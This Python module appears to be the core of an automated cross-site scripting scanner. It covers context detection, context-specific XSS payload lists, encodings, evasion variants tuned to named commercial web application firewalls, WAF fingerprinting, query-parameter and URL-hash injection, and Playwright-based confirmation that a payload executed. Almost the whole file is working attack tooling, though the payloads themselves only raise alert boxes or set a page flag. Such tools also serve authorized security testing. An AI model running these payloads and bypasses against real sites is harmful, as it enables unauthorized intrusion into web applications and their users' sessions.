"""Context detection, payload construction, evasion, and headless proof."""
import random, re, string

try:
    from playwright.sync_api import sync_playwright
    HEADLESS = True
except Exception:
    HEADLESS = False

MARK = "zqx"
ENCODINGS = ["raw", "html", "hex", "unicode"]

SINKS = ["innerHTML", "outerHTML", "document.write", "insertAdjacentHTML", "eval(",
         "setTimeout(", "setInterval(", "Function(", "location.hash", "location.search",
         "location.href", "$(", ".html("]
SOURCES = ["location.hash", "location.search", "location.href", "document.URL",
           "document.referrer", "window.name"]

BASE = {
    "html": ["<svg onload=alert(1)>", "<img src=x onerror=alert(1)>",
             "<script>alert(1)</script>", "<details open ontoggle=alert(1)>"],
    "attr_dq": ['"><svg onload=alert(1)>', '" onfocus=alert(1) autofocus x="',
                '"><img src=x onerror=alert(1)>', '" onmouseover=alert(1) x="'],
    "attr_sq": ["'><svg onload=alert(1)>", "' onfocus=alert(1) autofocus x='",
                "'><img src=x onerror=alert(1)>"],
    "attr_unq": [" onfocus=alert(1) autofocus x=", "><svg onload=alert(1)>",
                 " onmouseover=alert(1) "],
    "js_dq": ['";alert(1);//', '";document.body.dataset.zx=1;//',
              '\\";alert(1);//', '"-alert(1)-"'],
    "js_sq": ["';alert(1);//", "';document.body.dataset.zx=1;//", "'-alert(1)-'"],
    "js": ["alert(1)", ";alert(1);", "*/alert(1)/*"],
    "comment": ["--><svg onload=alert(1)>", "-->alert(1)<!--"],
    "tag": [" onload=alert(1) ", "/><svg onload=alert(1)>"],
    "area": ["alert(1)", "<svg onload=alert(1)>"],
}


def token(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def inject(url, param, val):
    from urllib.parse import urlsplit, parse_qs, urlencode
    p = urlsplit(url)
    q = parse_qs(p.query, keep_blank_values=True)
    q[param] = [val]
    return p._replace(query=urlencode(q, doseq=True)).geturl()


def csp_report(headers):
    h = headers.get("Content-Security-Policy", "") or ""
    low = h.lower()
    inline = True
    if "script-src" in low:
        inline = "unsafe-inline" in low
    return {"inline": inline, "header": h[:300]}


def _enc(val, enc):
    if enc == "raw":
        return val
    if enc == "html":
        out = val.replace("&", "&amp;").replace("<", "&#x3C;")
        out = out.replace(">", "&#x3E;").replace('"', "&#x22;")
        return out.replace("'", "&#x27;")
    if enc == "hex":
        return "".join(c if c.isalnum() else "\\x%02x" % ord(c) for c in val)
    if enc == "unicode":
        return "".join(c if c.isalnum() else "\\u%04x" % ord(c) for c in val)
    return val


def build(ctx, enc="raw", js=False):
    pool = BASE.get(ctx) or BASE["html"]
    out = []
    for p in pool:
        e = _enc(p, enc)
        out.append(e)
        if js and not ctx.startswith("js"):
            out.append(f"';{p};'")
    return out


def evade(payload, waf_names):
    out = [payload]
    names = [w.lower() for w in waf_names]
    if any(n in names for n in ("cloudflare", "akamai", "imperva", "incapsula", "f5",
                                "aws waf", "sucuri", "wordfence")):
        out.append(payload.replace("<svg", "<SVG").replace("alert(1)", "alert`1`"))
        out.append(payload.replace(" ", "/**/"))
        out.append(payload.replace("<svg", "<svg\n"))
        out.append(payload.replace("alert(1)", "confirm(1)"))
        out.append(payload.replace("<img", "<img\t"))
    else:
        out.append(payload.replace("alert(1)", "alert(document.domain)"))
    seen, uniq = set(), []
    for v in out:
        if v not in seen:
            seen.add(v)
            uniq.append(v)
    return uniq


def detect_context(text, mark):
    i = text.find(mark)
    if i < 0:
        return "html", ""
    lo, hi = max(0, i - 90), min(len(text), i + 90)
    win = text[lo:hi]
    before = text[max(0, i - 300):i]
    if re.search(r"<script[^>]*>[^<]*$", before, re.I):
        q = text[i - 1] if i else ""
        return ("js_dq" if q == '"' else "js_sq" if q == "'" else "js"), win
    if before.rstrip().endswith("<!--"):
        return "comment", win
    q = text[i - 1] if i else ""
    lt = before.rfind("<")
    gt = before.rfind(">")
    in_tag = lt > gt
    if q == '"':
        return ("attr_dq" if in_tag else "js_dq"), win
    if q == "'":
        return ("attr_sq" if in_tag else "js_sq"), win
    if in_tag:
        return "attr_unq", win
    return "html", win


def dom_candidates(js):
    out = []
    for line in js.splitlines():
        if not any(s in line for s in SINKS):
            continue
        srcs = [s for s in SOURCES if s in js]
        sink = next((s for s in SINKS if s in line), "sink")
        out.append({"sink": sink.strip("(."), "sources": srcs or ["unknown"],
                    "snippet": line.strip()[:160]})
    return out


def hash_urls(url):
    base = url.split("#")[0]
    return [f"{base}#<svg onload=alert(1)>", f"{base}#\"><img src=x onerror=alert(1)>",
            f"{base}#javascript:alert(1)"]


def waf(headers, body):
    found = []
    blob = (str(headers) + " " + (body or "")).lower()
    for name, sig in (("cloudflare", "cf-ray"), ("akamai", "akamai"), ("imperva", "incapsula"),
                      ("f5", "bigip"), ("aws waf", "awswaf"), ("sucuri", "sucuri"),
                      ("wordfence", "wordfence"), ("fastly", "fastly")):
        if sig in blob:
            found.append(name)
    if "cloudflare" in blob and "cf-mitigated" in blob:
        found.append("cloudflare-challenge")
    return found


def prove(url, timeout=15000):
    """Return (executed, reasons, error). Dialog / pageerror / DOM flag all count."""
    if not HEADLESS:
        return False, [], "playwright missing"
    fired, err = [], ""
    try:
        with sync_playwright() as p:
            b = p.chromium.launch(headless=True, args=["--no-sandbox",
                                                       "--disable-dev-shm-usage"])
            ctx = b.new_context(ignore_https_errors=True,
                                user_agent="Mozilla/5.0 (compatible; xsslab)")
            page = ctx.new_page()

            def on_dialog(d):
                fired.append(f"dialog:{d.message[:40]}")
                try:
                    d.dismiss()
                except Exception:
                    pass

            page.on("dialog", on_dialog)
            page.on("pageerror", lambda e: fired.append(f"pageerror:{str(e)[:60]}"))
            page.goto(url, wait_until="domcontentloaded", timeout=timeout)
            page.wait_for_timeout(1500)
            try:
                if page.evaluate("() => !!document.body && document.body.dataset.zx === '1'"):
                    fired.append("dom:flag")
            except Exception:
                pass
            try:
                if page.evaluate("() => document.title.indexOf('zqx') === 0"):
                    fired.append("dom:title")
            except Exception:
                pass
            b.close()
    except Exception as e:
        err = str(e).splitlines()[0][:160]
    return bool(fired), fired, err